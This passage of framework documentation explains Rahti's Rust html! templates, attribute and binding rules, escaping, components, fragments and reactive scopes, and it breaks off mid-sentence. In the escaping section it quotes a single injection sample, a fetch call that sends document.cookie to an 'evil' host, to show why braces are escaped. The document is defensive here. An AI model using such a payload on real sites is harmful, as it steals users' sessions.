# Rendering and Components

## Templates

Format with `cargo rahti fmt`, which formats Rust and authored markup, and
verify with `cargo rahti fmt --check`. Use four-space nesting, separate lines for
nested elements, and wrapped long attribute lists. Keep client `{…}` and
server `@{…}` contents intact; a long expression may exceed the line width.
Keep visible spaces inside quoted text. See "Formatting authored markup" in
`configuration-and-tooling.md` for the scope and preservation rules.

A template is markup written as Rust tokens: `html! { … }`. Only a `<script>`
or `<style>` body is a string — one raw string literal.

```rust
html! {
    <section class="card">
        <h1>@{server_title}</h1>
        <p>"Don't worry — text is a quoted string."</p>
        <button onclick={setCount(count + 1)} hidden={done}>"Clicked "{count}" times"</button>
        <script>r##"
            // Plain JavaScript: 'single quotes', `templates` and "#fff" all work.
            const [count, setCount] = pp.state(@{initial_count});
            const done = false;
        "##</script>
    </section>
}
```

The markup is tokens, so Rust tooling reads it: rust-analyzer completes,
renames and jumps to definition inside `@{…}`, a Rust error is reported on the
exact token, and `html!` works inside `macro_rules!` like any other macro.
JavaScript and CSS go in a raw string, where nothing is lexed as Rust. Two
dialects stand out from the HTML:

| Syntax | Owner | Evaluation time |
| --- | --- | --- |
| `@{rust_expression}` | Rust/Rahti | server render |
| `{javascript_expression}` | PulsePoint | browser render |

- **Text** is a quoted string, `<p>"Hello"</p>`, written to the page as it is
  — apostrophes, `#` and any punctuation included. Write every piece of text
  quoted. Several pieces sit side by
  side: `"Clicked "{count}" times"`. Whitespace between tokens is never text,
  so a space that belongs on the page goes inside the quotes. Inside the
  quotes a `<`, `>` or bare `&` is escaped for you, and a character reference
  such as `&lt;` or `&amp;` passes through as written. Write a literal brace
  as `&#123;`/`&#125;`.
- **Attributes** are written as in HTML. A literal value is a quoted string,
  `class="card"`; a PulsePoint binding is a braced expression, `hidden={!open}`;
  a server value is `@{…}`, `href=@{url}`. A handler is a binding,
  `onclick={save()}` — a quoted handler is a compile error naming that form.
- **A binding is JavaScript the Rust lexer reads as tokens**, then copies
  through exactly as written. Use double-quoted strings inside one, `"a"`; a
  multi-character `'…'` string or a template literal does not lex, so logic
  that needs them belongs in the script as a named function. A backtick in
  a binding is rustc's ``unknown start of token: ` ``; write
  `"Hello "{name}` as text, `title={"Hello " + name}` in an attribute, and
  the template literal itself in the script (see "Template Literals" in
  `pulsepoint.md`).
- **`<script>` and `<style>`** bodies are always written `r##"…"##` and reach
  the browser exactly as written — quotes, `"#fff"`, `querySelector("#id")`,
  template literals and comments included. Two `#`s is the one spelling:
  `html!` refuses `r"…"` and `r#"…"#` with that form. Only a body that itself
  contains `"##` takes a third, `r###"…"###`. `@{expr}` inside a script
  renders a Rust value as JavaScript (see "Escaping and Trusted Markup"); write
  `@@{` for a literal `@{`. A body written as tokens is a compile error.
- **Comments** are Rust comments, `// …`, and are not sent to the browser.
- **A template nested in `@{…}`** is another `html!`:
  `@{Html::concat(items.iter().map(|i| html! { <li>@{i}</li> }))}`. Written
  in a block's own markup it is part of that block: a `{…}` binding or
  handler in it reads that block's scope and is checked against its script.
  Prefer a component, or build a list with no client code in Rust above the
  template. A template built above the template, or in a function, reads
  the scope of the block that renders it; see "Names a Block Can Read" in
  `pulsepoint.md`.
- **A `macro_rules!` variable** substitutes wherever the markup is tokens: a
  tag name (`<$tag>`), an attribute value (`title=$label`), text (`$text`),
  inside `@{…}`, and inside a `{…}` binding, where the rest of the binding
  stays as written:

  ```rust
  macro_rules! dot {
      ($i:literal) => {
          html! { <circle cx={points[$i]?.x} cy={points[$i]?.y} r="3"></circle> }
      };
  }

  dot!(0) // <circle cx="{points[0]?.x}" cy="{points[0]?.y}" r="3"></circle>
  ```

  The `html!` a macro writes is a template built on its own, whatever
  template the macro is called in: `points` is read in the block that
  renders the circle.

  Nothing is substituted inside a string, which is Rust's rule for every
  macro: a `<script>` or `<style>` body, quoted text, and a quoted attribute
  value keep `$i` as those two characters. To pass a value into a script,
  bind it in the macro above the template, `let index = $i;`, and write the
  server value in the script, `const index = @{index};`. A repetition `$(…)*`
  inside a `{…}` binding is refused (`RAHTI_MACRO_VARIABLE`); pass the whole
  binding, braces included, as one `tt` variable — `cx=$cx`, called as
  `dot!({points[0]?.x})`. Prefer a component with typed props to a macro
  whenever the variable is a value and not a piece of syntax.

Compute values in plain Rust above the template and interpolate names
(`@{title}`, not `@{user.profile().display_name()}`): the template stays
readable, and every error — `html!`'s own or rustc's — is reported on the
token that caused it.

The two dialects also print differently. `@{…}` renders a Rust value through
`Render`, so `false` renders `false`. `Render` is implemented for `Html`,
`&str`, `String`, `char`, `bool`, the integer and float types, a reference to
any of them, and an `Option` of any of them. Any other type — a `Uuid`, a
date, a `Cow<str>` — is an unsatisfied `Render` bound at the `@{…}`:
interpolate `@{value.to_string()}`, or format the value in Rust above the
template. `{…}` serializes its result the way
React serializes a JSX child, so a `bool` or an `Option::None` seeded into the
browser renders as *nothing at all* — a correct value with no visible output.
The complete table, including the attribute rules, is under "Value Rendering"
in `pulsepoint.md`; read it before binding a value that is not a string or a
number.

## Roots, Raw-Text Elements, and Attributes

An `html!` block produces one rooted markup value. A document doctype may
precede the document root. Void elements are self-closing in authored markup.

Attribute forms:

```rust
<a href=@{url}>@{label}</a>
<input value={name} oninput={setName(target.value)} />
```

A PulsePoint binding is a braced expression; a server value is `@{…}`.
Rahti quotes dynamic attributes in emitted HTML, and client
expressions remain present for PulsePoint. A bare `true`, `false` or
negative number is not an attribute value — `disabled=true` is a compile
error: write `disabled=@{true}`, or the bare attribute `disabled`.

An attribute name is written as it appears in markup: letters, digits, `-`,
and `:` for a namespace prefix — `data-user-id`, `aria-label`, `xlink:href`,
`xml:space`.

### Whether an Attribute Is Written

An `@{…}` value decides whether its attribute appears at all.

| Value | Renders |
| --- | --- |
| anything ordinary | `name="value"` |
| `Option::None` | nothing |
| `Option::Some(v)` | whatever `v` renders |
| `true` on a boolean attribute | `name=""` |
| `false` on a boolean attribute | nothing |
| `true` / `false` anywhere else | `name="true"` / `name="false"` |

```rust
<a href=@{maybe_url}>"Profile"</a>       // no href when None
<input disabled=@{is_locked} />          // no disabled when false
<span aria-hidden=@{decorative}>"…"</span> // aria-hidden="false" when false
```

A *boolean attribute* is one HTML reads by presence, and which one that is
depends on the name — decided at compile time, not by the value's type. The
list is the HTML specification's: `allowfullscreen`, `async`, `autofocus`,
`autoplay`, `checked`, `controls`, `default`, `defer`, `disabled`, `download`,
`formnovalidate`, `hidden`, `inert`, `ismap`, `itemscope`, `loop`, `multiple`,
`muted`, `nomodule`, `novalidate`, `open`, `playsinline`, `readonly`,
`required`, `reversed`, `selected`, and the three `shadowroot*` attributes.

What is *not* on it matters as much. `aria-*` attributes are enumerated:
`aria-hidden="false"` is a different thing from no `aria-hidden` at all, and
dropping it would change what a screen reader announces. So are
`contenteditable`, `draggable`, `spellcheck`, `translate` and `autocomplete`,
which read their values as words. A `bool` written on any of them renders as
the word it is.

Nothing here changes a literal: `<input required>` and `hidden="until-found"`
are written exactly as typed.

### Spreading Attributes

`@{..expr}` writes a set of attributes computed in Rust:

```rust
let extra = Attrs::new().set("id", "avatar").unset("stroke-width");

html! {
    <svg class="size-4" stroke-width="2" @{..extra}>"…"</svg>
}
```

```html
<svg class="size-4" id="avatar">…</svg>
```

Two dots, and inside `@{…}` — the server dialect, spreading a Rust value
when the page is rendered. Three dots without the `@`, `{...object}`, are the
client spread: PulsePoint spreads a JavaScript object from the block's script
in the browser, and follows it as state changes (see "Template syntax" in
`pulsepoint.md`). The two never trade places: `@{...attrs}` is refused, and
`{...object}` reads only names the block's script declares.

An attribute written later replaces one written earlier, in place, so where
the spread sits is what it means: after the attributes it overrides them,
before them it supplies defaults. `Attrs::unset` removes an attribute
outright, which no value can express.

`@{..expr}` takes anything implementing `Attributes`: `Attrs`, pairs in an
array, slice, `Vec` or map, and an `Option` of any of them — so a spread that
is sometimes nothing is `@{..maybe}` rather than a branch around the tag. A
`HashMap` spreads in sorted order, because markup that changes between two
runs of the same code cannot be reviewed.

Names are validated and values escaped, the same as everywhere else, braces
included: a spread value is data and never opens a client expression. A name
markup cannot carry is dropped and reported through `debug_assert!` —
development says so, and a release build serves the page without that one
attribute. `pp-component` is the client runtime's and a spread never writes
it. A native handler name is refused the same way: a spread never writes
`onclick`, or any other `on…`, from a string value, because the runtime
would run it as JavaScript — a caller's handler travels in `bindings`. A
handler that `@{..bindings}` brings onto a root element that writes an
`on…={…}` of its own is dropped too; see "Events" in `pulsepoint.md`.

A spread is for elements. A component takes typed props, so a component that
forwards attributes declares one — `attrs: Attrs` — and the caller passes it
by name; an unknown prop stays a compile error rather than becoming an HTML
attribute nobody meant to write.

### Client Props: `bindings: Bindings`

A `{…}` written on a component tag is a client expression, so the component
function receives its source rather than a value. All of a tag's `{…}` props
arrive in one parameter, `bindings: Bindings`; spreading it puts them on the
element the component renders, where the runtime evaluates them in the
caller's scope:

```rust
use crate::rahti::{Bindings, Html, component, html};

#[component]
pub fn Button(bindings: Bindings, children: Html) -> Html {
    html! { <button class="btn" @{..bindings}>@{children}</button> }
}

// <Button onclick={save()} title={label}>"Save"</Button>
// renders <button class="btn" pp-onclick="{save()}" title="{label}">Save</button>
```

Client binding names may contain hyphens or namespace separators, just as
HTML attributes do: `<Button aria-pressed={selected} data-state={state}
pp-ref={button}>"Select"</Button>`. These names are entries in `Bindings`,
not Rust parameter names. A static or server-interpolated attribute still
uses the component's explicit `attrs` prop; ordinary typed props remain
Rust identifiers. A `{…}` prop whose name is a Rust keyword is the entry
under its HTML name: `<Label for={fieldId} />` arrives as the `for` binding.
Unsupported directives are refused on component tags too.

Each binding keeps its authored expression. A native handler (`onclick`)
travels in inert compiler-owned `pp-on*` metadata, which PulsePoint removes
when it installs the registered event listener. Everything else — a value, `on-select`, a
`pp-ref` — as an expression in braces.

A handler on a tag is a prop of the component, as a value is. `Button`
above has no script and no binding of its own, so it has no scope and
renders in its caller's: the handler is written on the `<button>` as the
caller's own. A component with a `<script>` is handed the handler as the
function `pp.props.onclick`, and the element it spreads `bindings` on, its
root included, is given a call of it, `pp.props.onclick?.(event)`. Either
way a click runs what the caller wrote, with the caller's names; see
"Events" in `pulsepoint.md`. Only `html!` builds a `Bindings`,
from the source written at the tag, so its expressions stay live. A tag that
writes a `{…}` prop on a component without a `bindings` parameter is a
compile error naming the field.

Every other spread value is data, braces escaped. Client code is written in
`html!` and nowhere else: that is where it is compiled into the application,
and the browser runtime runs nothing that was not, so a binding a component
assembled from a Rust string would never run. A component passes a caller's
bindings on by spreading `bindings`, and combines attribute sets with `merge`
and `only`:

```rust
let attrs = Attrs::new().set("title", "{not code}"); // data: braces escaped
let merged = own.merge(&caller);                     // last-wins
let aria = caller.only(|name| name.starts_with("aria-"));
```

`attrs.get("class")` and `attrs.names()` read what a caller's set carries
before a component adds to it; `bindings.is_empty()` and `bindings.iter()`
do the same for a tag's client props.

`<script>` and `<style>` bodies are raw text. Browser JavaScript/CSS braces
remain literal. `@{...}` is supported inside `<script>`; it is not lifted
inside `<style>`.

### Class composition and Tailwind conflicts

`Attrs::merge` combines attribute sets, last attribute wins. It does not
merge the Tailwind utilities inside a `class` value. A Rust helper that
joins class strings also does not resolve CSS conflicts. In Tailwind
projects, use the existing browser `twMerge` in a compiled binding or script;
do not add a Rust merger or construct a binding by formatting a Rust string.
Pass server class data through `@{...}` in the script and bind an element
inside that script's root. For the complete example, helper availability,
and CSS-engine rules, read "Tailwind class merging: agent contract" in
`configuration-and-tooling.md`.

### Scripts

A `<script>` body is JavaScript exactly as written — comments, single
quotes, template literals and regex literals included:

```rust
html! {
    <section>
        <p>{greeting}</p>
        <script>r##"
            // Comments stay.
            const name = @{Json(&user.name)};
            const [greeting, setGreeting] = pp.state(`Hello, ${name}!`);
            const color = "#4f46e5";
        "##</script>
    </section>
}
```

A bare `<script>` is the component's script. `html!` compiles it when the
application is built, and the page carries only an empty element naming it,
`<script pp-script="…" pp-data='[…]'></script>`; the browser runtime runs the
compiled function from the client registry. JavaScript that is not valid is a
compile error on the template.

Each `@{expr}` is a server value. Its value is written as JSON into the
element's `pp-data`, and the compiled script reads it where the `@{…}` stood,
so an `@{…}` goes where a JavaScript value goes — `const name =
@{Json(&user.name)};`, `pp.state(@{count})` — never inside a string literal or
as part of a name. Write `@@{` for a literal `@{`. A `<script>` with
attributes — `type="application/json"`, `src` — is not a component script and
is written as it stands, its `@{…}` rendered in place. Keep large modules in
`public/js/` and load them with `import()`.

### What `@{…}` Accepts

A value of a type `@{…}` cannot write is a compile error that names the form
to write, and ends with the `cargo rahti explain` command for it.

| Place | Accepts | Anything else |
| --- | --- | --- |
| Markup and attribute values, `<p>@{value}</p>`, `title=@{value}` | a string, a number, a `bool`, a `char`, `Html`, an `Option` of one | `@{value.to_string()}`, a field of it, or `Html::concat(…)` for a list (`RAHTI_RENDER`) |
| A `<script>`, `const row = @{value};` | a string, a number, a `bool`, a `char`, an `Option` of one | `@{Json(&value)}`, whose type derives `serde::Serialize` (`RAHTI_RENDER_JS`) |
| A spread, `<div @{..value}>` | `Attrs`, `Bindings`, an array, slice, `Vec` or map of `(name, value)` string pairs, an `Option` of one | name the attribute: `title=@{value}` (`RAHTI_SPREAD`) |

```rust
#[derive(serde::Serialize)]
pub struct Row {
    pub name: String,
}

// error: `Row` cannot be written into a `<script>` with `@{…}`
//        wrap it as `Json(&value)`
const row = @{row};

// compiles
const row = @{Json(&row)};
```

rustc underlines the value the error is about: the expression between the
braces in markup, in an attribute and in a spread. A value in a `<script>`
is inside one string, so its error is reported at the line that script's
`r##"` opens on, and names the type that was written.

## Escaping and Trusted Markup

Rust strings and values are escaped in text and attribute position. Attributes
also escape quotes. Braces are escaped too, as `&#123;` and `&#125;`, so a
stored value such as `{fetch('//evil/' + document.cookie)}` shows as text and
never even looks like a binding. The escaping is what protects it: the browser
runtime never compiles page text, but a live `{…}` it finds is still looked up
— a bare name reads the block's state, and the exact source of a compiled
binding runs that binding.

- `Html::escape(text)` creates safe text markup.
- `Html::from_raw(raw)` trusts the caller completely; use only with sanitized
  or framework-authored markup. Its braces are not escaped, and the runtime
  evaluates a `{…}` in it when that is a bare name in scope or the exact source
  of a binding some template compiled — so never pass request data through it.
- `Html::empty()` represents no output.
- `Html::concat(iter)` joins several `Html` fragments in order.
- `Option<T: Render>` renders its value or nothing.

The values of a component script's `@{…}` arrive as JSON: integers, floats and
booleans as numbers and booleans, strings and `char`s as JSON strings,
`Option::None` and a non-finite float as `null`, and `Json(&serializable_value)`
as objects and arrays. In a typed `<script>` the same text is written in
place, with `<` neutralized so a value cannot close the script.

A `{…}` inside quoted text or a quoted attribute value is a compile error when
it holds a JavaScript expression — `"Hi {name}"`, `class="row {active}"` —
because the runtime would read it as code no template compiled. Write the
binding outside the quotes: `"Hi "{name}`, `class={"row " + active}`. Braces
around anything that is not an expression are text
(`data-config="{&quot;a&quot;: 1}"`). To show a brace as text, use a brace
character reference such as `"&#123;user&#125;"`; the macro protects it so the
browser runtime does not treat it as a binding.

A dollar sign before a binding is a dollar sign and a binding: `"$"{price}`
renders `$10.00`, as does a value ending in `$`, as in `@{symbol}{price}`, and
a reference such as `"&#36;"{price}`. PulsePoint keeps a `${…}` it reads in a
loop row as literal text, so `html!` writes the sign as a binding of its own,
`{"$"}{price}`, which compiles into the client registry like any other. To show
the placeholder itself, write `"$&#123;price&#125;"`.

A page that shows a brace as text is served inside the root layout's deferred
`<template pp-component>` (see "Layouts" in `routing.md`), and the browser
decodes one layer of character references as it parses that template. Rahti
therefore writes such a page one encoding layer higher (`&amp;#123;`),
skipping `<script>` and `<style>` bodies, so a value's `&#123;` still reaches
the runtime as a reference. Markup outside `@{children}`, such as `<head>`, is
parsed once and shows `&#123;` as a brace directly.

## Components

A component is an ordinary PascalCase Rust function, in a snake_case file
under `src/components/`: `Card` in `card.rs`, `NodeCard` in `node_card.rs`.
The file's name is its module's, so the build refuses `NodeCard.rs` and names
the file to rename it to.

```rust
use crate::rahti::{Html, component, html};

#[component]
pub fn Card(title: &str, children: Html) -> Html {
    html! {
        <section>
            <h2>@{title}</h2>
            @{children}
        </section>
    }
}
```

Call it as a tag. A tag name starting with a capital letter is a component —
no HTML tag starts uppercase — and its attributes name the function's
parameters:

```rust
<Card title="Profile">
    <p>"Ada"</p>
</Card>
```

A prop value is a Rust expression: a literal as written (`title="Profile"`,
`count=3`), or `@{expr}` for anything computed. A bare prop is the boolean
shorthand — `<Card wide>` passes `wide: true`. A client `{…}` on a component
tag is not a typed prop: it arrives in the component's `bindings: Bindings`
parameter (see "Client Props"), and is a compile error — no field
`bindings` — on a component that declares none. A value written without
`@{…}` is one literal token, a string or an unsigned number: `wide=false`
and `offset=-3` are compile errors, written `wide=@{false}` and
`offset=@{-3}`.

A tag passes a value the way the call would: a `&str` parameter takes
`@{&title}` where `title` is a `String`, and a `&[T]` parameter takes
`@{&rows}` where `rows` is a `Vec<T>` or an array. A value of another type is
reported at that value.

A prop is written on the tag as HTML writes it, also when its name is a Rust
keyword: `<Input type="number" />`, `<Label for="email" />`. The raw
identifier belongs only in the component's declaration and body —
`r#type: &str` and `@{r#type}` — and never on the tag, where `html!`
refuses `r#type="number"` with the HTML spelling to write:

```rust
use crate::rahti::{Html, component, html};

#[component]
pub fn Input(r#type: &str, name: &str) -> Html {
    html! {
        <input type=@{r#type} name=@{name} />
    }
}
```

```rust
<Input type="number" name="quantity" />
```

The tag form is compile-time sugar over the function call. `Card` is still an
ordinary function, and the call form is what expression contexts use — a
loop, a condition, a `map`:

```rust
@{Html::concat(users.iter().map(|user| Card(user, Html::empty())))}
```

A prop's value is held to the parameter's type where it is written, and
passed as a call would pass it: `title=@{&title}` with `title: String` is the
`&str` the parameter takes, and `count=@{row}` for `count: u32` is
`mismatched types`, underlined at `{row}`.

An omitted prop takes its type's `Default` — `""`, `false`, `0`, `None`,
`Html::empty()` — so a forgotten prop compiles and renders that default; a
prop whose type has no `Default` is an unsatisfied trait bound at the tag.
That bound covers every prop of the component, passed or omitted: a
component with a parameter such as `&User`, `&Vec<T>` or `impl Fn` cannot be
called as a tag. Declare the prop as an `Option` — `user: Option<&User>`,
passed as `user=@{Some(&user)}` — or call the component with the call form.
The other prop mistakes fail with rustc's ordinary struct-literal errors: an
unknown one is "no field named", a doubled one is "specified more than once". Behind the tag, `#[component]` generates a hidden
props struct sharing the function's name; the one `use` that imports the
component imports both, and an aliased import
(`use lib::Button as Installed;` → `<Installed … />`) carries the pair along.

Rules:

- use `#[component]` with no arguments;
- name the function in PascalCase — the capital is what makes a tag resolve
  to it;
- return `Html`;
- end branches/returns in the `html!` value being returned;
- take props as normal typed Rust arguments;
- keep one root — a literal element, a single component tag (see
  Composition below), or a `<>…</>` fragment (see Fragments below);
- write client `{…}` bindings inside the root, not on it: root attributes
  are evaluated in the caller's scope, so `html!` refuses a component's own
  `{…}` on its root (handlers and `pp-ref` excepted — see "Events" in
  `pulsepoint.md`);
- do not manually stamp `pp-component` unless implementing a deliberate
  framework boundary.

The attribute stamps a stable component identifier derived from function name
and source location. That boundary gives each rendered instance its own
PulsePoint state.

A component with nothing for the browser to run needs no boundary and is
served as plain markup, with no `pp-component` on its root: no `<script>`,
no `{…}` binding, handler or `pp-*` directive anywhere in its template, no
`bindings` forwarded, and no markup handed to it. A badge that writes its
`text: &str` into a `<span>` is such a component, and a hundred of them in a
list cost a hundred spans and nothing else. Markup handed in decides at
render time: a component that places `@{children}` or any other `Html`
value is named when that value is not empty, because what it was handed may
carry client code that reads the boundary. Nothing is written differently
for either case, and a component gains its boundary the moment its template
gains client code.

A `page.rs`, `layout.rs`, `error.rs` or `not-found.rs` under `app/` is named
the same way, from its path, and by the same rule: a block in such a file
with no client code — the page itself, or a row a helper in the file builds
with `html!` — is plain markup, named only when markup it places carries
client code. A `loading.rs` is static markup shipped in every document and
is not stamped. The one
block shaped differently is a document — a root layout, whose single parent
element is `<html>`. Stamping that element would make the whole document a
component, so `html!` writes the name on a boundary around its
`@{children}` instead: the page as it is when it carries no client code,
readable without JavaScript, and a `<template pp-component="...">` when it
does. See "Layouts" in `routing.md`.

## Composition

A block — a page, or another component — may render a component tag as its
whole output:

```rust
#[component]
pub fn Spotlight(children: Html) -> Html {
    html! {
        <Card title="Spotlight">@{children}</Card>
    }
}
```

A block rooted in a component tag owns no element of its own, so it takes no
`pp-component` marker and adds no reactive scope: it dissolves into the
component it renders, exactly as a React wrapper that returns another
component contributes no DOM. The browser runtime reads one identity per
element, and that element is the inner component's. Consequences:

- a wrapper that only forwards props and children needs no element around
  the inner tag;
- a component that carries its own `<script>` keeps an element root — or a
  fragment root, which is one — since a dissolved wrapper has no block for
  the script to live in;
- a page rooted in a component tag ships no page marker; the children the
  page writes between the tags are still the page's own fragments, named by
  the file as always;
- a root layout keeps its literal `<html>` root — a document's doctype and
  document element are written in the layout, with components inside them.

## Fragments

A block that renders siblings may root itself in `<>…</>`:

```rust
#[component]
pub fn Pair(label: &str, children: Html) -> Html {
    html! {
        <>
            <dt>@{label}</dt>
            <dd>@{children}</dd>
        </>
    }
}
```

The fragment ships as a comment pair carrying the block's name:

```html
<!--pp:pair_3f2a91c8--><dt>Role</dt><dd>Engineer</dd><!--/pp-->
```

Comments are legal in every content context, so the served markup stays
valid wherever the fragment lands — `<tbody>`, `<ul>`, `<select>` included —
and a page served without its deferred template (see "Layouts" in
`routing.md`) renders the siblings bare, exactly as written.
At hydration the browser runtime turns the pair into a live wrapper that
carries the name: that is where the block's `<script>` lives and where its
re-renders happen, so a fragment-rooted component keeps its own state like
any other. The wrapper is a layout-invisible element — the siblings take
part in the parent's flex, grid, or flow as direct items, and cells in a
`<tr>` stay in the table's columns — and inside `<svg>` it is a `<g>`.

A block with no client code — no binding, handler, `pp-for` or `<script>`,
its children included — has no scope to own, so its fragment ships unnamed:

```html
<!--pp:--><option value="s">Small</option><option value="l">Large</option><!--/pp-->
```

The runtime renders an unnamed fragment's siblings as written, in the
enclosing scope: it drops the markers and adds no wrapper, so static rows
are their `<tbody>`'s own (`table.rows`, `tbody > tr` and the accessibility
tree see them) and static items are their list's.

A fragment of cells or rows is a component in its own right:

```rust
#[component]
pub fn Cells(label: &str) -> Html {
    html! {
        <>
            <td>@{label}": "{count}</td>
            <td>
                <button type="button" onclick={setCount(count + 1)}>"+"</button>
            </td>
            <script>r##"
                const [count, setCount] = pp.state(0);
            "##</script>
        </>
    }
}

// <table><tbody><tr><Cells label="Visits" /></tr></tbody></table>
```

Rules and consequences:

- a fragment is a *root* — of an `html!` block, or of the children between a
  component's tags. Inside an element, siblings need no wrapper and the form
  is refused;
- fragment-rooted children of a component tag are a single named block, so
  bindings and a script inside them share one scope — the multi-root escape
  from the reactive boundary rule's unstamped shapes;
- under `<select>`, `<optgroup>` and `<colgroup>` no wrapper element can
  live, so a fragment there is grouping only. A static one (`<option>`s from
  a component) is unnamed and renders as written. One with client code is
  refused at hydration with `[PP-ERROR] Fragment component "…" was not
  mounted`, and its `<script>` is dropped; give it a single root element or
  move its state into the component that renders the `<select>`;
- write the `<tbody>` around a fragment of rows: the browser's parser puts
  rows written straight into a `<table>` under a `<tbody>` it adds, which
  splits the fragment's markers, and a named fragment split that way is
  refused the same way;
- after hydration the wrapper is an element in the DOM, so a CSS child
  selector (`.parent > *`, `tr > td`) sees it rather than the siblings.
  Prefer class selectors inside fragments;
- a root layout still writes `<html>` literally — a fragment is not a
  document.

## Children

Children are not implicit in the function: declare `children: Html`, then
write `@{children}` where they render — it is the only form that places
them; `html!` refuses `<slot />` (`RAHTI_SLOT`) and names this one. At the call site they are what sits between the tags —
markup, text, other component tags, `@{…}` values, or several
siblings, joined in order:

```rust
<Card title="Profile">
    <p>"Ada"</p>
    <Badge text="Rust" />
</Card>
```

An empty tag pair — `<Card title="…"></Card>` — passes `Html::empty()`. A
self-closing tag passes no `children` argument at all: it is the form for a
component that declares none, and a component that does declare one receives
`Html::empty()`.

Children built in Rust are handed in with `@{…}`, or passed positionally
through the call form. They are markup the component places in its own
scope: a `{…}` binding or handler in them reads the writer's state only
where the component has no scope of its own. Handed to a component with a
`<script>`, a name of the writer's is a `ReferenceError` on the page, which
Rahti reports in development as the page is rendered
(`RAHTI_UNSCOPED_BINDING`). Children that read the writer's state are
written as markup between the tags; see "Names a Block Can Read" in
`pulsepoint.md`. For repeated children:

```rust
let rows = Html::concat(items.iter().map(|item| html! {
    <li>@{item}</li>
}));
```

```rust
<Card title="Rows">
    <ul>@{rows}</ul>
</Card>
```

A component that takes `children` and passes them on writes `@{children}`
between the next component's tags, alone or beside markup of its own:

```rust
#[component]
pub fn Section(title: &str, children: Html) -> Html {
    html! {
        <section>
            <Panel title=@{title}>
                <h3>{heading}</h3>
                @{children}
            </Panel>
            <script>r##"const heading = "Totals";"##</script>
        </section>
    }
}
```

The children keep the block that wrote them as their owner at every level:
`{heading}` reads `Section`'s scope, and a page's
`<Section title="…"><b>{count}</b></Section>` keeps `{count}` the page's,
updated when the page's state changes. That holds when the receiving
component renders `@{children}` inside its own `pp-for` (the children render
once per row) and when the passing component sits in a page's `pp-for`, with
the children reading the loop variable. Children written inside children that
carry a `<script>` of their own were written by that block: in
`<Card><div><Dialog>{summary}</Dialog><script>…</script></div></Card>`,
`{summary}` reads the state the `<div>`'s script declares.

## Reactive Boundary Rule

Each stamped `html!`/component block is a PulsePoint scope — and children
written between component tags read the scope of the block that wrote them,
the way React children close over the component that rendered them. Which
serialization the children take is decided per child block:

- **Children carrying a client `{…}` binding** — in text, as an element
  attribute value, or as a prop on a component tag — and no `<script>` of
  their own ship as `<template pp-owner="…">…</template>` inside the
  component's boundary. The runtime renders the template in the owner's
  scope and re-renders it whenever the owner's state changes, so
  `<Badge>{count}</Badge>` follows the page's `count`, and so does
  `<Card><Input value={query} /></Card>`: the inner component writes the
  prop on its root, which is evaluated in the owner's scope. Owned content
  is inert markup until hydration.
- **Children carrying their own `<script>`** are a self-contained block: a
  single root is stamped `pp-component` — the same block a separate
  `html! { … }` child argument is — and its bindings resolve against state
  it declares itself, never the caller's. The script goes inside that root;
  see "One Script, Inside Its Block" below.
- **Static children** are served inline and are not named, in a page as in
  a component. On a page with no client code at all they are visible
  without JavaScript; see "Layouts" in `routing.md`.

Two shapes read the scope of the component that places them instead:
children rooted in `<>…</>` keep the fragment's own-block stamping even when
they carry bindings, and `Html` built in Rust and handed over as `@{expr}` is
a value the writing template cannot see into. Both render inside the boundary
of the component that places them, read its scope rather than the caller's,
and re-render with its state. Handed on between another component's tags,
they travel unwrapped, so the component that finally places them is the last
one in the chain:

```rust
// Panel hands its children to PanelBody, which places them.
<Panel>
    <>
        <dt>"Open"</dt>
        <dd>{open}</dd> // PanelBody's `open`, not Panel's or the page's
    </>
</Panel>
```

To read the writer's state through a handoff, write the children with a
binding and no fragment: those ship wrapped for their owner and keep it at
every level.

`Html` built in Rust reads the scope of the block that renders it. What
every scope has is the same wherever it lands: `pp.props.…` of the component
that places it, loop rows of its own template, a handler's event, window
names. Any other name a template with no `<script>` reads, built on its own
in a `let` or a function, is that block's: the writer's while the writer's
block renders it, directly or through components with no scope of their
own, and a component's once it is handed to one that has a `<script>`. In
development Rahti follows the value and reports a name the rendering block
does not declare (`RAHTI_UNSCOPED_BINDING`, in `.rahti/dev.log` for the
route, with the `file.rs:line` of the binding); see "Names a Block Can Read"
in `pulsepoint.md` for what is and is not reported.
Written inside a server value of a block's own markup,
`@{if admin { html! { … } } else { Html::empty() }}`, a template is part of
that block and reads its scope; inside a server value between a component's
tags it is handed to that component like any other `Html`.

State, functions, and the script that declares them still belong together: a
reusable interactive child should be its own `#[component]` or carry its own
script inside its own root.

### Write It Once

Markup, bindings and script functions are written once; a copy is a
duplicate to remove, not a second implementation to keep in step. When the
same element with the same handlers, or the same script function, is about
to appear in a second place, stop and give it one home:

| What is about to be copied | Where it goes |
| --- | --- |
| An element with its handlers, the state they change, the functions they call | a `#[component]`; see "Wrapping a Native Input" |
| A function that renders nothing: a formatter, a slice of a list, a date helper | a module under `public/js/`; see "Shared Client Helpers" in `pulsepoint.md` |
| Markup with no client code | a `#[component]` with typed props |

`cargo rahti check` compares the functions every template script declares
and fails on one written in more than one script, as
`RAHTI_DUPLICATE_CLIENT_CODE`, naming every copy with its `file:line`. Two
functions are the same when their parameters and bodies match once comments
and spacing are set aside; a different name does not make a copy a different
function. A body of 32 characters or more counts the second time it is
written; a shorter body of two statements or more counts the third time. A
one-statement function every page has its own reason to write, such as
`function close() { setOpen(false); }`, is never reported.

A function that only passes values on is wiring, not a copy, and its length
never makes it a duplicate; with two statements it counts the third time, as
any short body does. Two components arrive at the same wiring between their
own state and their own functions without either copying the other. A body
is wiring when every statement is one call that meets both of these:

- **The function called is a bare name**: `setSelected(…)`, `announce(…)`,
  also after `return` or `await`. A dotted call is not:
  `window.format.money(…)`, `input.current.focus()`,
  `event.preventDefault()`.
- **Every argument is a name, a dotted path, a number or a plain string**:
  `select(id, row.id, 2, "row")`. Anything computed is not: a call inside
  the call (`setSorts(next(sorts))`), an operator (`setCount(count + 1)`), an
  object, an array, an arrow function, a template literal.

```javascript
const commit = (next) => { setSelected(next); announce(next); };  // wiring
const close = () => setOpen(false);                               // wiring
const bump = () => { setCount(count + 1); };                      // computes: compared
const sortBy = (key) => { setSorts(window.tables.next(sorts, key)); };  // computes: compared
```

The last line is the one to read twice. Moving a function into
`window.tables` and then writing the same one-line wrapper around it in two
scripts leaves a copy: the wrapper holds the state's name, the helper's name
and how the two are joined, and that is what both scripts repeat. Do not
rename a parameter, reorder statements or split the wrapper to get past the
check; give the repeated thing its one home:

- **The two blocks are the same control** (the same header that sorts, the
  same toolbar): the element, its handler, the state and the wrapper move
  into one `#[component]`, and each page passes its data as props.
- **The two blocks are different** and only the call is alike: drop the
  wrapper and write the call where it is used,
